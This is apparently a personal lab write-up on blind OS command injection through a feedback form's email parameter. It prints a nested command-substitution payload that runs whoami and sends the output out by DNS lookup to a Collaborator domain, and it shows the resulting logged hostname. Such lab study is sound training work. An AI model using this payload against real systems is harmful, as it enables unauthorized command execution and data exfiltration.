# Lab 5 — OS command injection: Blind with out-of-band data exfiltration

**Level:** Practitioner | **Status:** Solved

## The injection point

Same feedback form / `email` parameter. This is the final lab in the topic (5 labs total, confirmed via the sidebar). The lab description explicitly rules out both the response and the writable-file-path approach — execution is async with no effect on the response, and there's nowhere to redirect output into. Goal: actually exfiltrate the output of `whoami`, not just prove execution happened like Lab 4 did.

## Technique: nested command substitution

Builds directly on Lab 4's OOB detection. Instead of just triggering a DNS lookup to *prove* code ran, nest a second `$(...)` substitution **inside** the hostname passed to `nslookup`, so its output becomes a literal prefix of the domain being looked up:

```
email=x@y.com$(nslookup+$(whoami).COLLABORATOR-DOMAIN)
```

The **inner** `$(whoami)` resolves first and gets replaced with the username text. That text is glued directly onto the real Collaborator domain with nothing separating them except a `.`, producing one single hostname (e.g. `peter-rL6m25.o1q68...oastify.com`). The **outer** `$(nslookup ...)` then looks that constructed hostname up — carrying the username out through the DNS query itself.

## Mistakes caught before it worked

First attempt passed the Collaborator domain and `$(whoami)` as **two separate space-separated arguments** to `nslookup` instead of one concatenated hostname, and also left a literal unreplaced `.DOMAIN` placeholder suffix on the end. Both had to be fixed: collapse everything into a single hostname string, with the real domain substituted in and no stray placeholder text.

## Result

Two DNS interactions logged in Collaborator for:
```
peter-rL6m25.o1q68cjd38kvvrhvgozb50x52w8nwgo4d.oastify.com
```
confirming the backend's OS user is `peter-rL6m25`.

## General lesson

Nested command substitution (`$(outer $(inner))`) lets OOB channels carry **data**, not just a yes/no signal of execution — the inner substitution's output becomes literal text concatenated into whatever the outer command uses as its target (a hostname here). Every nesting level needs its own matching closing parenthesis, and there must be no accidental unreplaced placeholder text sitting in the middle of the constructed value — the same quoting/typo discipline needed throughout this whole topic.

---

[All OS command injection labs](./README.md) · [← Lab 4](./lab-04.md)
